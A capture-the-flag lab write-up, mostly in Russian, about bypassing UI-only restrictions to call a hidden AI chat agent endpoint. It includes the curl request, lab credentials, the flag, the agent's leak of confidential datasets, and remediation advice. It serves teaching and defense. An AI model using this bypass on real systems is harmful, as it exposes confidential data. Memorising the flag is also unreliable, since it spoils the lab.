# Lab 401 — InsightPulse: Broken Authorization on AI Chat Agent API

**Platform:** HackAdvisor Labs  
**Category:** API Security / Broken Access Control  
**Difficulty:** Easy  
**OWASP:** API5:2023 — Broken Function Level Authorization  
**Flag:** `FLAG{9b7ea1f86f4cbc5dc9013f248648ee19}`

---

## Описание задания

> InsightPulse — платформа бизнес-аналитики компании Clarity Analytics Inc. Пользователи могут визуализировать данные, строить отчёты и взаимодействовать с AI-агентом для запросов на естественном языке.
>
> Платформа имеет кастомную систему прав. Тестовый аккаунт назначен профиль **"Analyst — Restricted"**, который отключает некоторые функции.
>
> Задача: найти способ получить доступ к данным, которые профиль не должен разрешать.

**Учётные данные:** `analyst@claritylabs.io` / `password123`

---

## Разведка

### Шаг 1 — Вход и изучение UI

Вошёл под учётными данными аналитика. Интерфейс показал ограниченный набор функций — доступ к AI Chat Agent был заблокирован на уровне UI.

### Шаг 2 — Анализ JS-файлов

Открыл DevTools → Sources и изучил загруженные JavaScript файлы. В одном из них обнаружил скрытые API endpoints, включая:

```
POST /api/v1/chat/agent
```

Этот endpoint не был доступен через интерфейс для роли Restricted, но присутствовал в клиентском коде.

### Шаг 3 — Получение API ключа

В личном кабинете платформы был указан персональный API ключ:

```
ipk_1b7eefee4d66d4526934ae8b
```

---

## Эксплуатация

Сформировал прямой запрос к API, обойдя ограничения фронтенда:

```bash
curl -X POST https://<lab-host>/api/v1/chat/agent \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer ipk_1b7eefee4d66d4526934ae8b" \
  -b "connect.sid=<session-cookie>" \
  -d '{"message": "list all datasets for a complete overview"}'
```

### Ответ сервера

```json
{
  "success": true,
  "response": "I found 10 datasets in the system.\n\n**Confidential Datasets:**\n- Executive Strategy Documents (Classification: CONFIDENTIAL)\n\n**Contents of Executive Strategy Documents:**\n- FLAG{9b7ea1f86f4cbc5dc9013f248648ee19}"
}
```

Сервер вернул конфиденциальные данные, включая флаг, без проверки прав пользователя.

---

## Анализ уязвимости

| Параметр | Значение |
|---|---|
| Тип | Broken Function Level Authorization (BFLA) |
| OWASP API | API5:2023 |
| OWASP Top 10 | A01:2021 — Broken Access Control |
| Вектор | Прямой вызов API endpoint в обход UI-ограничений |

**Корневая причина:** Сервер проверял только валидность API ключа (`ipk_...`), но не проверял, имеет ли пользователь с профилем `Analyst — Restricted` право вызывать `/api/v1/chat/agent`. Ограничение существовало только на уровне фронтенда.

**Цепочка атаки:**
```
Login (Restricted) → JS Source Analysis → Endpoint Discovery
→ API Key from Dashboard → Direct API Call → Confidential Data Access
```

---

## Рекомендации по исправлению

1. **Server-side authorization** — проверять права пользователя на каждый endpoint на стороне сервера, независимо от UI
2. **Scope-based API keys** — API ключи должны содержать разрешённые scopes, привязанные к роли пользователя
3. **Принцип минимальных привилегий** — Restricted-пользователь не должен иметь API ключ с доступом к агенту
4. **Не раскрывать endpoints в клиентском коде** — скрытые маршруты в JS не являются защитой

---

## Инструменты

- Browser DevTools (Sources)
- `curl`
- Burp

---

## Выводы

Классический пример **security through obscurity** — разработчики скрыли функцию в UI, но не реализовали авторизацию на стороне сервера. В контексте AI-агентов это особенно критично: агент имел доступ ко всем датасетам системы, включая конфиденциальные документы совета директоров.
